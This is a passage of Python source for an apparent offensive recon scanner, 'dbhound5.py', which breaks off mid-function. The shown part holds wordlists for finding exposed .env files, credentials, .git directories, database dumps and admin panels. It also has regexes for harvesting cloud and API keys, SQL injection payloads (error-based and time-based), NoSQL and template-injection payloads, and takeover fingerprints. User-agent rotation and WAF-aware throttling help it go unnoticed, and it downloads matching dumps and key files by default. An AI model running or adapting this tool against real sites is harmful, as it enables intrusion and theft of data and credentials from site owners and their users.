#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
dbhound5.py v5.0 — комплексный рекон-сканер с адаптивным rate-limit

ЯДРО СКОРОСТИ
  * токен-бакет на хост + глобальный, джиттер, лимиты параллельности
  * Retry-After (число и HTTP-дата), RateLimit-Reset/Remaining
  * 429/503 → мгновенное половинение скорости хоста, плавный подъём после серии OK
  * circuit breaker на замолчавший хост, детект WAF/софт-бана по телу
  * бюджеты по числу запросов и по времени, мягкая остановка по Ctrl-C

МОДУЛИ (52)
  .env, gitignore, конфиги, VCS + дамп .git, дампы, админки, API, GraphQL, OpenAPI,
  листинги, бэкапы, sourcemap, JS-эндпоинты, методы, параметры, обход 403,
  нулевой байт/обрезка/LFI-NUL, инъекции в БД (error/union/bool/time/NoSQL/LDAP),
  SSTI, LFI, open redirect, SSRF, CRLF, XSS, XXE, actuator, debug, WP, phpinfo,
  дефолтные креды, IDOR, CORS, Host-header, takeover, DNS (TXT/AXFR),
  S3-бакеты, rate-limit-проба, кэш, заголовки, куки, JWT, CSP, fingerprint.

Сборка: build.bat / dbhound.spec
"""

import argparse
import base64
import hashlib
import html as htmllib
import json
import math
import os
import random
import re
import signal
import socket
import struct
import string
import sys
import threading
import time
import zlib
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import dataclass, field
from datetime import datetime, timezone
from email.utils import parsedate_to_datetime
from urllib.parse import (urlparse, urlencode, parse_qsl, urlsplit, urlunsplit,
                          quote, unquote)

import requests
from requests.adapters import HTTPAdapter

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass

if os.name == "nt" and sys.stdout.isatty():
    os.system("")

socket.setdefaulttimeout(5)
FROZEN = getattr(sys, "frozen", False)
BASE_DIR = os.environ.get("KESTREL_HOUND_HOME") or (os.path.dirname(sys.executable) if FROZEN else os.path.dirname(os.path.abspath(__file__)))
INI = os.path.join(BASE_DIR, "dbhound.ini")

C = {"CRIT": "\033[1;91m", "HIGH": "\033[1;31m", "MED": "\033[1;33m", "LOW": "\033[1;36m",
     "INFO": "\033[0;37m", "OK": "\033[1;32m", "R": "\033[0m", "DIM": "\033[2m",
     "DL": "\033[1;95m", "T": "\033[1;96m", "W": "\033[1;93m"}


def no_color():
    for k in list(C):
        C[k] = ""


# ══════════════════════════════ СЛОВАРИ ══════════════════════════════

SUBS = """www mail webmail smtp pop imap mx ns1 ns2 dns vpn remote gateway router firewall
ftp sftp ssh git gitlab gitea bitbucket svn jenkins ci cd build deploy drone argocd
dev develop development developer dev1 dev2 dev3 test tests testing tester qa stage staging stg
preprod prod production live beta alpha demo sandbox lab labs experimental preview canary
app apps api apis api1 api2 api-dev api-test api-staging api-prod rest graphql grpc
admin administrator panel cp cpanel whm manage manager dashboard portal console
db database databases mysql postgres postgresql mssql oracle sql sqlite redis mongo mongodb
data backup backups dump dumps archive archives store storage s3 files file upload uploads
static assets cdn media img images video docs doc wiki help support kb knowledge
status monitor monitoring metrics grafana prometheus kibana elastic search logs log
internal intranet corp office hr erp crm jira confluence sonar nexus
blog shop store cart pay payment billing invoice checkout
mobile m wap touch old new legacy v1 v2 v3 staging2 beta2
auth sso login signin accounts account user users profile members customer
mailer email newsletter lists proxy cache edge lb haproxy nginx apache varnish
smtp2 mx1 mx2 relay bounce imap4 pop3 webdav autodiscover owa exchange
s3-1 bucket assets1 files2 img2 static1 static2 cdn1 media1
k8s kube kubernetes docker registry harbor rancher
sql1 db1 db2 mysql1 pg1 mongo1 redis1 elastic1
jenkins2 build1 ci1 git1 git2 repo repos
internal1 intranet1 vpn1
monitor1 nagios zabbix sensu
jump bastion proxy1
""".split()

PATHS = """admin administrator adminpanel panel cp cpanel manage manager dashboard
login signin auth account user users profile register logout signup
api api/v1 api/v2 api/v3 api/v1.0 api/internal api/private api/public api/dev
rest graphql graphiql playground gql query
db database databases sql mysql postgres mssql oracle sqlite
data dumps dump backups backup bak old archive archives
export exports import imports migrate migration migrations
phpmyadmin pma myadmin mysqladmin adminer adminer.php adminer/index.php
dbadmin sqladmin sqlweb sqlbuddy phpPgAdmin webadmin
admin/db admin/database admin/sql admin/dump admin/backup admin/config
config configs cfg settings setup install env envs environments
console debug status health healthz ping info metrics server-status server-info
actuator actuator/env actuator/health actuator/heapdump actuator/mappings actuator/beans
swagger swagger-ui swagger.json swagger.yaml openapi.json openapi.yaml api-docs v2/api-docs v3/api-docs
docs redoc apidoc api/docs
test tests dev develop staging stage demo sandbox beta tmp temp cache logs log var storage files upload uploads download downloads
includes include inc lib libs src source app application core system vendor node_modules
assets static public private uploads/files files/upload
cron jobs queue worker task tasks webhook webhooks callback callbacks
internal intranet private secret shell cmd terminal exec
search find filter
xmlrpc.php wp-json wp-json/wp/v2/users wp-json/wp/v2/settings wp-admin wp-login.php
index.php index.html index.htm home main
robots.txt sitemap.xml sitemap_index.xml .well-known/security.txt
phpunit/phpunit/src/Util/PHP/eval-stdin.php
vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php
lib/phpunit/phpunit/src/Util/PHP/eval-stdin.php
vendor/phpunit/Util/PHP/eval-stdin.php
wp-includes/wlwmanifest.xml
artisan _ignition/execute-solution _ignition/health-check _debugbar/open
actuator/gateway/routes actuator/configprops actuator/httptrace actuator/loggers
.well-known/openid-configuration .well-known/assetlinks.json
crossdomain.xml clientaccesspolicy.xml humans.txt CHANGELOG.txt README.md
trace.php test.php info.php phpinfo.php _info.php _phpinfo.php
console/ login/ auth/ login/index.php
server-status?auto metrics prometheus
graphql/schema.graphql
telescope telescope/requests horizon
""".split()

ENV_ROOT = """.env .env.local .env.dev .env.dev.local .env.development .env.development.local
.env.development.sample .env.prod .env.prod.local .env.production .env.production.local
.env.stage .env.staging .env.staging.local .env.test .env.test.local .env.test.sample
.env.testing .env.testing.local .env.qa .env.uat .env.preprod .env.sandbox .env.live
.env.ci .env.travis .env.docker .env.docker.dev .env.vault .env.int .env.alpha .env.beta
.env.example .env.sample .env.template .env.dist .env.default .env.sample.php .env.php
.env.js .env.sh .env.txt .env.yaml .env.yml .env.json .env.ini .env.config .env.conf
.env.backup .env.back .env.bak .env.bkp .env.old .env.save .env.swp .env.tmp .env.copy
.env.orig .env.1 .env.2 .env.3 .env_1 .env1 .env_backup .env_bak .env_copy .env_old
.env_example .env_sample .env_private .env_secret .env.hidden .env.hide .env.key .env.project
.env.credentials .env.aws .env.db .env.mail .env.email .env.smtp .env.sendgrid
.env.www .env.site .env~ .env-db .env-example .env-sample .envrc .envs .env/
.env/.env .env/.env.bak .env/.env.local .env/.env.prod
env env.backup env.bak env.example env.save env.txt env.yaml env.json env.php env.js env.rb
env.list env.template secret.env secrets.env example.env sample.env config.env
environment .environment .flaskenv .env.production.example .env.local.example
.env.production.dist .env.local.dist .env.development.dist
""".split()

ENV_DIRS = """admin admin-app admin-panel administrator api api-backend api-node api-server api/v1 api/v2
apis app app-order-client app1-static app2-static apps apps/client assets audio awstats
back back-api back-end back-end/app backend backend-api backend/config backup backups basic-network
be beta bitcoind blog blue bookchain-client bootstrap boxes/oracle-vagrant-boxes/ContainerRegistry
build cardea/backend cgi-bin charts/liveObjects chat-client client client-app client/src
cloud cms code/api code/web codenames-frontend collab-connect-web-application/server
collected_static community conf config core core/Datavase core/app core/persistence
cp crm cron cronlab cryo_project css current custom dashboard data database dataset1 dataset2
default delivery demo demo-app deploy deployment developer development dev dev-env dev_env
directories dist django django-blog docker docker-compose docker/app docker/compose/withMongo
docker/compose/withPostgres docker/database docker/db docker/postgres docs dotfiles download
downloads e2e engine env env/dockers/mariadb-test env/dockers/php-apache env/example env/template
environments/local environments/production error errors example examples exapi export fastlane
favicons favs fe fedex fhir-api files fileserver films finalVersion/lcomernbootcamp/projbackend
FIRST_CONFIG first-network fisdom/fisdom fixtures/blocks fixtures/flight fixtures/kitchensink
flask flask_test_uploads fm font-icons fonts front front-app front-empathy front-end front/src
frontend frontend/react frontend/vue frontendfinaltest ftp ftpmaster github-connect grems-api
grems-frontend Hash hasura Helmetjs hgs-static higlass-website home horde hotpot-app-frontend
htdocs html http httpboot HUNIV_migration icon icons image_data Imagebord images img install
InstantCV/server items javascript js js-plugin jsrelay jupyter khanlinks kibana kodenames-server
kolab-syncroton Kubernetes lab laravel latest layout lcomernbootcamp/projbackend leafer-app
ledger_sync legal lemonldap-ng-doc letsencrypt lib Library libs linux local localhost locally
log logging login logs main main_user manual market marketing master media memcached
mentorg-lava-docker micro-app-react micro-app-react-communication minified misc Modix/ClientApp
monerod mongodb/config/dev monitoring/compose moodledata msks munki_repo music
MyRentals.Web/ClientApp name new new-js news-app nginx nginx-server niffler-frontend node node-api
node/backend node_modules nodeapi nodeweb noVNC nuxt old old-site old_site oldsanta ops/vagrant
option orientdb-client outputs owncloud packages/api packages/app packages/client packages/frontend
packages/web packed page-editor panel parity Passportjs patchwork path pfbe pictures playground
plugin_static post-deployment/.vscode postfixadmin price_hawk_client prisma private prod production
profile projbackend project project_root protected psnlink pt2/countries/src pt8/library-backend-gql
pub public public_html public_root qa question2 qv-frontend rabbitmq-cluster rails-api/react-app
rasax react react_todo redmine repo repos repository resources resources/docker resources/docker/mysql
resources/docker/phpmyadmin resourcesync rest restapi results robots root rosterBack roundcube
roundcubemail routes run rust-backend rust-backend/dao s-with-me-front saas samples/chatroom/chatroom-spa
samples/docker/deploymentscripts script scripts scripts/fvt secret secrets selfish-darling-backend
Serve_time_server serve-browserbench Server_with_db server server/api server/config server/laravel
server/src/persistence service services services/adminer services/documents services/graylog
services/jaeger services/minio services/monitoring services/portainer services/registry services/traefik
sessions settings shared shibboleth shop Simple_server site site-library sitemaps sites sitestatic
Socketio source sources Sources/API spearmint spikes/config-material-app SpotiApps src src/add-auth/express
src/assembly src/character-service src/client/mobile src/core/tests/dotenv-files src/gameprovider-service
src/main/front-end src/renderer srv srv6_controller/controller srv6_controller/examples
srv6_controller/node-manager st-js-be-2020-movies-two stackato-pkg stag stage staging staging/api
staging/backend staging/frontend static static-collected static-html static-root static_prod
static_root static_user staticfiles stats stg storage storage/app/private storage/framework
strapi stripe symfony system system-config target temanr9 temanr10 temp template templates terraform
test test-network test/aries-js-worker/fixtures test/fixtures test/fixtures/app_types/node
test/fixtures/app_types/rails test/integration/env-config/app testfiles testing testing/docker
tests tests/drupal-test tests/todo-react testwork_json theme theme_static thumb thumbs tiedostot tmp
tmp/config tools ts/prime ubuntu ui unixtime unsplash-downloader upfiles upload uploads urlmem-app
user v1 v2 v3 var var/backup vendor vm-docker-compose vod_installer vue vue-end/vue-til
vue/vuecli vue_CRM wap web web-dist web/api webroot_path website websocket webstatic webui well-known
whturk windows/tests/9.2.x windows/tests/9.3.x wordpress work workspace wp wp-content wp-content/backup
wp-content/backups wp-content/uploads wp-includes wp-login www www-data xampp xx-final/vue-heroes
zmusic-frontend""".split()

DUMP_NAMES = """dump dumps backup backups db database data sql mysql postgres sqlite site www full
export exports all complete latest prod production old new copy users accounts customers orders
payment members admin auth data1 data2 site1 main prod-db livedb""".split()

DUMP_EXTS = [".sql", ".sql.gz", ".sql.zip", ".sql.tar.gz", ".db", ".db3", ".sqlite", ".sqlite3",
             ".mdb", ".dbf", ".accdb", ".zip", ".tar", ".tar.gz", ".tgz", ".rar", ".7z", ".gz",
             ".bz2", ".dump", ".bak", ".old", ".backup"]

BACKUP_SUFFIX = [".bak", ".old", ".orig", ".save", ".swp", "~", ".backup", ".copy", ".tmp",
                 ".txt", ".json", ".zip", ".tar.gz", ".sql", ".gz", ".dist", ".sample",
                 ".1", ".2", ".bk", ".bkp", ".sav"]

CONFIG_FILES = """.env config.json config.js config.php config.yml config.yaml config.xml config.ini
config.php.bak config.php~ config.php.old config.php.save config.php.swp config.php.txt
wp-config.php wp-config.php.bak wp-config.php~ wp-config.php.old wp-config.php.save
wp-config.bak wp-config.old wp-config.php.txt wp-config.php.orig wp-config-sample.php
settings.py settings.php settings.json local_settings.py settings.php.bak settings.php.old
database.yml database.json database.php db.php db.json db.conf db.yml
credentials.json credentials.yml credentials.txt secrets.json secrets.yml secrets.yaml secrets.txt
private.key private.json keys.json api-keys.json api_keys.json apikeys.json
docker-compose.yml docker-compose.yaml docker-compose.override.yml docker-compose.dev.yml
Dockerfile .dockerignore composer.json composer.lock package.json package-lock.json yarn.lock
.htaccess .htpasswd .htaccess.bak web.config web.config.bak
phpinfo.php info.php test.php php_info.php i.php _info.php _phpinfo.php infophp.php
.aws/credentials .aws/config .npmrc .git-credentials .netrc .s3cfg .boto .pypirc .dockerignore
appsettings.json appsettings.Development.json appsettings.Production.json appsettings.Staging.json
application.properties application.yml application-dev.properties application-prod.properties
config/database.php config/config.php config/settings.php config/secrets.yml config/master.key
config/parameters.yml config/env.php config/env.json config/database.json config/database.yml
terraform.tfstate terraform.tfstate.backup terraform.tfvars terraform.tfvars.json
google-services.json service-account.json firebase-config.js firebase.json .firebaserc
local.settings.json connectionstrings.json deployment-config.json stack.json now.json vercel.json
connection.php.bak conn.php.bak connect.php.bak configuration.php.bak config.inc.php.bak
core/config.php core/config.bak info.php.bak settings.php.bak
aws.json aws.yml aws.env credentials.ini stripe.json stripe.yaml sendgrid_keys.json
storage/oauth-private.key storage/oauth-public.key storage/logs/laravel.log bootstrap/cache/config.php
.env.local.bak .env.production.bak .env.example.bak
""".split()

ADMIN_PATHS = """phpmyadmin/index.php pma/index.php adminer.php adminer/index.php
mysql/index.php db/index.php database/index.php sql/index.php
phpMyAdmin/index.php phpmyadmin/ myadmin/index.php sqladmin/index.php dbadmin.php
admin/db.php admin/database.php admin/sql.php adminer-4.8.1.php adminer-4.7.9.php
phpminiadmin.php mysqladmin.php phpMyAdmin/ pma/ adminer/ adminer-4.6.3.php
admin/phpinfo.php admin/info.php admin/login admin/login.php admin/index.php
manager/html host-manager/html
""".split()

API_PATHS = """swagger.json swagger.yaml openapi.json openapi.yaml api-docs v2/api-docs v3/api-docs
api/swagger.json api/openapi.json swagger-ui.html swagger-ui/ docs api/docs redoc.html
graphql graphiql playground api/graphql gql query api/query
api/users api/accounts api/admin api/config api/status api/health api/env api/info
api/v1/users api/v1/accounts api/v1/admin api/v1/config api/v1/auth api/v1/environment
api/v1/status api/v1/health api/v2/users api/v2/config
api/graphql/schema.graphql graphql/schema.graphql schema.graphql
""".split()

VCS = [".git/HEAD", ".git/config", ".git/index", ".git/logs/HEAD", ".git/packed-refs",
       ".git/refs/heads/master", ".git/refs/heads/main", ".git/info/exclude",
       ".git/COMMIT_EDITMSG", ".git/description", ".git/ORIG_HEAD", ".git/FETCH_HEAD",
       ".svn/entries", ".svn/wc.db", ".hg/requires", ".hg/hgrc", ".bzr/branch/format",
       ".DS_Store", "CVS/Entries", ".gitignore", ".dockerignore", ".npmignore",
       ".gitmodules", ".gitattributes", ".editorconfig", ".travis.yml", ".gitlab-ci.yml"]

IGNORE_FILES = [".gitignore", ".dockerignore", ".npmignore", ".git/info/exclude", ".gitmodules"]

PARAMS = """id user user_id uid pid page p page_id cat category cat_id item item_id file filename
filepath path dir folder url link src redirect next q query search s keyword term name title type
mode action do cmd debug test admin token key api_key apikey auth sort order limit offset count num
size format callback json view template lang locale date from to email pass password pwd username
data value body content ids filter where select sort_by fields include expand page_size
""".split()

DL_EXTS = {".sql", ".db", ".db3", ".sqlite", ".sqlite3", ".mdb", ".dbf", ".accdb", ".zip", ".tar",
           ".tgz", ".rar", ".7z", ".gz", ".bz2", ".dump", ".bak", ".old", ".backup", ".json",
           ".yml", ".yaml", ".ini", ".env", ".conf", ".config", ".properties", ".xml", ".log",
           ".txt", ".pem", ".key", ".crt", ".p12", ".jks", ".swp", ".save", ".orig", ".dist",
           ".sample", ".tfstate", ".tfvars", ".plist", ".map", ".graphql", ".md", ".yml"}

DL_CTYPES = ("application/json", "application/octet-stream", "application/sql",
             "application/x-sqlite3", "application/zip", "application/x-gzip", "application/gzip",
             "application/x-tar", "application/x-bzip2", "text/plain", "application/x-ndjson",
             "application/x-yaml", "text/x-sql", "application/x-pem-file", "application/x-httpd-php")

SECRETS = [("aws-access-key", r"AKIA[0-9A-Z]{16}"),
           ("aws-secret", r"(?i)aws_?secret_?access_?key\s*[=:]\s*['\"]?([A-Za-z0-9/+=]{40})"),
           ("private-key", r"-----BEGIN (?:RSA |EC |OPENSSH |PGP |DSA )?PRIVATE KEY-----"),
           ("db-uri", r"(?i)\b(?:mysql|postgres|postgresql|mongodb(?:\+srv)?|redis|amqp|mssql|sqlserver|clickhouse)://[^\s'\"<>]{6,160}"),
           ("db-password", r"(?i)\b(?:db_?)?pass(?:word|wd)?\s*[=:]\s*['\"]?([^'\"\s]{5,64})"),
           ("jwt", r"eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{8,}"),
           ("google-api-key", r"AIza[0-9A-Za-z_-]{35}"),
           ("stripe-key", r"(?:sk|pk)_(?:live|test)_[0-9a-zA-Z]{16,}"),
           ("slack-token", r"xox[baprs]-[0-9A-Za-z-]{10,}"),
           ("github-token", r"gh[pousr]_[A-Za-z0-9]{36,}"),
           ("sendgrid-key", r"SG\.[A-Za-z0-9_-]{22}\.[A-Za-z0-9_-]{43}"),
           ("twilio-key", r"SK[0-9a-fA-F]{32}"),
           ("mailgun-key", r"key-[0-9a-zA-Z]{32}"),
           ("npm-token", r"npm_[A-Za-z0-9]{36}"),
           ("sql-dump", r"(?i)(-- MySQL dump|-- PostgreSQL database dump|INSERT INTO `)"),
           ("putty-key", r"PuTTY-User-Key-File")]

SECRET_RE = [(n, re.compile(p)) for n, p in SECRETS]

ERROR_SIGNS = ["SQL syntax", "You have an error in your SQL", "Warning: mysql", "Warning: mysqli",
               "pg_query", "PostgreSQL", "PSQLException", "ORA-0", "Microsoft OLE DB",
               "ODBC SQL Server", "Unclosed quotation mark", "SQLite3::", "System.Data.SQLite",
               "syntax error at or near", "Unknown column", "SQLSTATE[", "SequelizeDatabaseError",
               "MongoError", "MongoServerError", "BSONTypeError", "Uncaught PDOException",
               "CastError", "PrismaClientKnownRequestError", "Doctrine\\DBAL"]

DB_ERROR_RE = re.compile("|".join(re.escape(s) for s in ERROR_SIGNS), re.I)

SQLI_ERR = ["'", "\"", "')", "';", "'-- -", "'#", "' OR '1'='1", "\\", "1'", "')-- -"]
SQLI_TIME = [("' AND SLEEP(3)-- -", 3), ("' AND pg_sleep(3)-- -", 3),
             ("';WAITFOR DELAY '0:0:3'-- -", 3), ("' AND SLEEP(3)#", 3)]
NOSQL = ['{"$ne":null}', '{"$gt":""}', '{"$regex":".*"}']
SSTI = [("{{7*7}}", "49"), ("${7*7}", "49"), ("<%=7*7%>", "49"), ("#{7*7}", "49")]
REDIRECT_PAYLOADS = ["//example.org", "https://example.org", "/\\example.org", "///example.org",
                     "https:example.org", "//example.org/%2f..", "/%09/example.org"]

WAF_SIGNATURES = ["cloudflare", "akamai", "incapsula", "sucuri", "wordfence", "mod_security",
                  "awselb", "barracuda", "f5 big-ip", "citrix netscaler", "deny", "blocked"]

TAKEOVER_SIGNS = [
    ("github.io", ["There isn't a GitHub Pages site here"]),
    ("herokuapp.com", ["No such app", "heroku | no such app"]),
    ("s3.amazonaws.com", ["NoSuchBucket", "The specified bucket does not exist"]),
    ("azurewebsites.net", ["Error 404 - Web app not found"]),
    ("cloudapp.net", ["Error 404 - Web app not found"]),
    ("netlify.app", ["Not Found - Request ID"]),
    ("surge.sh", ["project not found"]),
    ("bitbucket.io", ["Repository not found"]),
    ("ghost.io", ["Domain is not configured"]),
    ("pantheonsite.io", ["The gods are wise"]),
    ("readthedocs.io", ["unknown to Read the Docs"]),
    ("cargo.site", ["404 Not Found"]),
    ("fastly.net", ["Fastly error: unknown domain"]),
    ("fly.dev", ["404 Not Found"]),
    ("vercel.app", ["DEPLOYMENT_NOT_FOUND"]),
    ("web.app", ["Site Not Found"]),
]

SECURITY_HEADERS = ["strict-transport-security", "content-security-policy", "x-frame-options",
                    "x-content-type-options", "referrer-policy", "permissions-policy",
                    "cross-origin-opener-policy", "cross-origin-resource-policy"]

UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
]

PRIO = [("db", 10), ("sql", 9), ("backup", 10), ("dump", 10), ("admin", 9), ("dev", 9),
        ("stage", 8), ("stg", 8), ("api", 8), ("git", 8), ("internal", 8), ("intranet", 8),
        ("panel", 7), ("test", 7), ("jenkins", 7), ("grafana", 7), ("kibana", 7),
        ("prod", 6), ("portal", 6), ("monitor", 6), ("old", 6), ("legacy", 6),
        ("beta", 5), ("demo", 5), ("sandbox", 5), ("status", 4)]

PRESETS = {
    "1": ('Quiet    — 1 RPS/host, 1 thread, pauses', dict(host_rps=1.0, host_conc=1, global_rps=4.0, conc=3, depth=1)),
    "2": ('Normal   — 4 RPS/host, 3 threads', dict(host_rps=4.0, host_conc=3, global_rps=15.0, conc=12, depth=2)),
    "3": ('Fast     — 10 RPS/host, 6 threads', dict(host_rps=10.0, host_conc=6, global_rps=40.0, conc=30, depth=3)),
    "4": ('Maximum  — 20 RPS/host, 10 threads', dict(host_rps=20.0, host_conc=10, global_rps=80.0, conc=60, depth=3)),
}

# порядок и минимальная глубина модулей
ORDER = [
    ("headers", "m_headers", 1), ("cookies", "m_cookies", 1), ("jwt", "m_jwt", 1),
    ("ratelimit", "m_ratelimit", 1), ("env", "m_env", 1), ("gitignore", "m_gitignore", 1),
    ("config", "m_config", 1), ("vcs", "m_vcs", 1), ("dumps", "m_dumps", 1),
    ("admin", "m_admin", 1), ("api", "m_api", 1), ("graphql", "m_graphql", 1),
    ("openapi", "m_openapi", 1), ("js", "m_js", 1), ("robots", "m_robots", 1),
    ("wellknown", "m_wellknown", 1), ("listing", "m_listing", 1), ("expand", "_consume_new", 1),
    ("backup", "m_backup", 1), ("actuator", "m_actuator", 1), ("debug", "m_debug", 1),
    ("phpinfo", "m_phpinfo", 1), ("wp", "m_wp", 1), ("cache", "m_cache", 1),
    ("cors", "m_cors", 2), ("hostheader", "m_hostheader", 2), ("methods", "m_methods", 2),
    ("params", "m_params", 2), ("bypass403", "m_403", 2), ("creds", "m_default_creds", 2),
    ("idor", "m_idor", 2),
    ("nullbyte", "m_nullbyte", 3), ("dbinj", "m_dbinj", 3), ("ssti", "m_ssti", 3),
    ("lfi", "m_lfi", 3), ("openredir", "m_openredir", 3), ("ssrf", "m_ssrf", 3),
    ("crlf", "m_crlf", 3), ("xss", "m_xss", 3), ("xxe", "m_xxe", 3),
    ("dns", "m_dns", 3), ("buckets", "m_buckets", 3), ("gitdump", "m_git_dump", 3),
]
MODULE_NAMES = [n for n, _, _ in ORDER]


# ══════════════════════════════ КОНФИГ ══════════════════════════════

@dataclass
class Cfg:
    root: str = ""
    scheme: str = "https"
    host_rps: float = 4.0
    global_rps: float = 15.0
    host_conc: int = 3
    conc: int = 12
    timeout: float = 10.0
    retries: int = 2
    depth: int = 2
    adaptive: bool = True
    jitter: float = 0.25
    cooldown: float = 8.0
    follow: bool = False
    insecure: bool = True
    proxies: dict = field(default_factory=dict)
    headers: dict = field(default_factory=dict)
    ua: str = UA_POOL[0]
    rotate_ua: bool = True
    wordlist: str = ""
    subs_wordlist: str = ""
    passive: bool = True
    subs: bool = True
    max_hosts: int = 250
    max_file: int = 26214400
    inline_cap: int = 262144
    download: bool = True
    download_all: bool = False
    outdir: str = ""
    include_re: str = ""
    exclude_re: str = ""
    skip403: bool = False
    only: set = field(default_factory=set)
    skip: set = field(default_factory=set)
    legacy_inj: bool = False
    no_inj: bool = False
    git_objects: int = 250
    baseline: str = ""
    known: set = field(default_factory=set)
    state_file: str = ""
    html: bool = True
    logfile: str = ""
    budget: object = None
    seen: set = field(default_factory=set)
    lock: threading.Lock = field(default_factory=threading.Lock)
    deadline: float = 0.0

# ══════════════════════════════ ДВИЖОК СКОРОСТИ ══════════════════════════════

class Budget:
    'Request counter and time budget.'
    def __init__(self, n=None, seconds=0.0):
        self.n = n
        self.used = 0
        self.lock = threading.Lock()
        self.deadline = time.monotonic() + seconds if seconds else 0.0
        self.stopped = False

    def take(self):
        if self.stopped:
            return False
        if self.deadline and time.monotonic() > self.deadline:
            self.stopped = True
            return False
        if self.n is None:
            with self.lock:
                self.used += 1
            return True
        with self.lock:
            if self.used >= self.n:
                self.stopped = True
                return False
            self.used += 1
            return True


class TokenBucket:
    def __init__(self, rate, burst=None):
        self.rate = max(rate, 0.05)
        self.capacity = max(burst or rate, 1.0)
        self.tokens = self.capacity
        self.ts = time.monotonic()
        self.lock = threading.Lock()

    def set_rate(self, rate):
        with self.lock:
            self.rate = max(rate, 0.05)
            self.capacity = max(self.rate, 1.0)
            self.tokens = min(self.tokens, self.capacity)

    def take(self, timeout=45.0):
        end = time.monotonic() + timeout
        while True:
            with self.lock:
                now = time.monotonic()
                self.tokens = min(self.capacity, self.tokens + (now - self.ts) * self.rate)
                self.ts = now
                if self.tokens >= 1.0:
                    self.tokens -= 1.0
                    return True
            if time.monotonic() > end:
                return False
            time.sleep(min(0.08, 1.0 / max(self.rate, 0.2)))


@dataclass
class HostState:
    host: str
    rps: float
    ceiling: float
    bucket: object
    sem: object
    lock: object = field(default_factory=threading.Lock)
    consec_err: int = 0
    consec_ok: int = 0
    throttles: int = 0
    blocked_until: float = 0.0
    requests: int = 0
    errors: int = 0
    open: bool = True
    waf: bool = False


class Engine:
    'Requests wrapper with rate control, retries, backoff and circuit breaking.'

    def __init__(self, cfg, rep):
        self.cfg, self.rep = cfg, rep
        if getattr(cfg, "budget", None) is None:
            cfg.budget = Budget()
        self.budget = cfg.budget
        self.gbucket = TokenBucket(cfg.global_rps, burst=max(cfg.global_rps, 2.0))
        self.gsem = threading.Semaphore(max(1, cfg.conc))
        self.states = {}
        self.slock = threading.Lock()
        self.tls = threading.local()

    def state(self, url):
        host = urlparse(url).netloc or "?"
        with self.slock:
            st = self.states.get(host)
            if st is None:
                st = HostState(host=host, rps=self.cfg.host_rps, ceiling=self.cfg.host_rps,
                               bucket=TokenBucket(self.cfg.host_rps),
                               sem=threading.Semaphore(max(1, self.cfg.host_conc)))
                self.states[host] = st
            return st

    def _on_success(self, st):
        st.requests += 1
        if not self.cfg.adaptive:
            return
        with st.lock:
            st.consec_err = 0
            st.consec_ok += 1
            if st.consec_ok >= 12 and st.rps < st.ceiling:
                st.rps = min(st.ceiling, st.rps * 1.2 + 0.05)
                st.bucket.set_rate(st.rps)
                st.consec_ok = 0

    def _on_throttle(self, st, retry_after=None, reason="throttle"):
        st.throttles += 1
        if not self.cfg.adaptive:
            time.sleep(min(5.0, self.cfg.cooldown))
            return
        with st.lock:
            st.consec_ok = 0
            st.rps = max(0.15, st.rps * 0.5)
            st.bucket.set_rate(st.rps)
            wait = retry_after if retry_after else min(30.0, 1.8 ** min(st.throttles, 5))
            st.blocked_until = time.monotonic() + wait + random.uniform(0, self.cfg.jitter)
        self.rep.add("INFO", "throttle", st.host,
                     f"{reason} → rps={st.rps:.2f}, pause {wait:.1f}s")

    def _on_error(self, st):
        st.errors += 1
        with st.lock:
            st.consec_ok = 0
            st.consec_err += 1
            if st.consec_err >= 6 and st.open:
                st.open = False
                self.rep.add("MED", "host-down", st.host, f"{st.consec_err} consecutive errors")

    def _wait_turn(self, st):
        while True:
            now = time.monotonic()
            with st.lock:
                until = st.blocked_until
            if until <= now:
                return
            time.sleep(min(until - now, 2.0))

    def _session(self):
        s = getattr(self.tls, "s", None)
        if s is None:
            s = requests.Session()
            ad = HTTPAdapter(pool_connections=128, pool_maxsize=128, max_retries=0)
            s.mount("http://", ad)
            s.mount("https://", ad)
            if self.cfg.proxies:
                s.proxies.update(self.cfg.proxies)
            self.tls.s = s
        return s

    @staticmethod
    def _retry_after(resp):
        v = resp.headers.get("Retry-After")
        if v:
            v = v.strip()
            try:
                return max(0.0, min(120.0, float(v)))
            except ValueError:
                try:
                    dt = parsedate_to_datetime(v)
                    if dt.tzinfo is None:
                        dt = dt.replace(tzinfo=timezone.utc)
                    return max(0.0, min(120.0,
                                        (dt - datetime.now(timezone.utc)).total_seconds()))
                except Exception:
                    pass
        for h in ("RateLimit-Reset", "X-RateLimit-Reset", "X-Rate-Limit-Reset"):
            v = resp.headers.get(h)
            if not v:
                continue
            try:
                return max(0.0, min(120.0, float(v.strip())))
            except ValueError:
                continue
        return None

    def _rate_hint(self, st, resp):
        rem = resp.headers.get("RateLimit-Remaining") or resp.headers.get("X-RateLimit-Remaining")
        if rem is None:
            return
        try:
            rem = int(rem.strip())
        except ValueError:
            return
        if rem <= 0:
            wait = self._retry_after(resp) or 5.0
            with st.lock:
                st.blocked_until = max(st.blocked_until, time.monotonic() + wait)
        elif rem < 5:
            with st.lock:
                st.rps = max(0.2, st.rps * 0.7)
                st.bucket.set_rate(st.rps)

    @staticmethod
    def _soft_ban(resp):
        if resp.status_code not in (200, 403, 503):
            return False
        try:
            body = resp.text[:4000].lower()
        except Exception:
            return False
        markers = ("too many requests", "rate limit", "rate-limit", "just a moment",
                   "attention required", "access denied", "checking your browser",
                   "ddos protection", "slow down")
        return any(m in body for m in markers)

    def req(self, method, url, body=None, headers=None, timeout=None, follow=None,
